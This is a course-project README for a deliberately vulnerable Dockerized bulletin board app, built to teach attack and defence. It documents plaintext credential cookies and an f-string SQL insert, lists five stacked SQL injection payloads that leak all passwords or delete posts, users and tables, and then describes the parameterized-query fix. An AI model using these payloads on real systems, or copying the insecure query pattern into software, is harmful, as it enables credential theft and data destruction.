# Group Project - Monitor a Web App and Detect Attacks

Final project for CS 457/557 exploring how to attack and defend a small web application environment.

## BBS (Bulletin Board System)
The basic bulletin board app is implemented.
Build with `docker compose build` and 
run with `docker compose up`

### Database Schema
Store posts in db as
id (pk), uid (fk -> users.id), content

Store users in db as
id (pk), username, password

### Vulnerabilities
The username and password are stored in a plaintext cookie, which makes MitM attacks
easy. 

The post creation process is subject to SQL injection.

## SQL Injection Demonstration and Prevention  
### 1. Vulnerable Endpoint (`/post`)
- Handled by `create_post()` in `bbs/bbs/posts.py`.
- Uses Python f-strings (`f"INSERT INTO posts (uid, content) VALUES ({uid},'{body}');"`) instead of parameterized queries, allowing stacked SQL queries.

#### Test Payloads (Submit via `/post` while logged in)
1. **Exfiltrate `users` table into the public message board:**
   ```sql
   hello'); INSERT INTO posts (uid, content) SELECT id, username || ':' || password FROM users; --

2. **Delete a specific post by ID:**
    ```sql
    ok'); DELETE FROM posts WHERE id = 1; --

3. **Delete a specific user and their posts:**
    ```sql
    ok'); DELETE FROM posts WHERE uid = (SELECT id FROM users WHERE username = 'bob'); DELETE FROM users WHERE username = 'bob'; --

4. **Drop the posts table:**
    ```sql
    bye'); DROP TABLE posts; --

5. **Drop the users table:**
    ```sql
    bye'); DROP TABLE users CASCADE; --

### 2. Prevention (`/post_safe`, `/login`, `/enroll`)
- `/post_safe` calls `create_post_safe()` in `bbs/bbs/posts.py`, which uses PostgreSQL `%s` parameterized queries for both the `username` lookup and the `INSERT` statements. 
- `/login` and `/enroll` in `bbs/bbs/users.py` also use `%s` parameterized queries.
- Therefore submitting any payload to the above `/post_safe` stores the string as a harmless plain text, preventing SQL Injection attacks. 
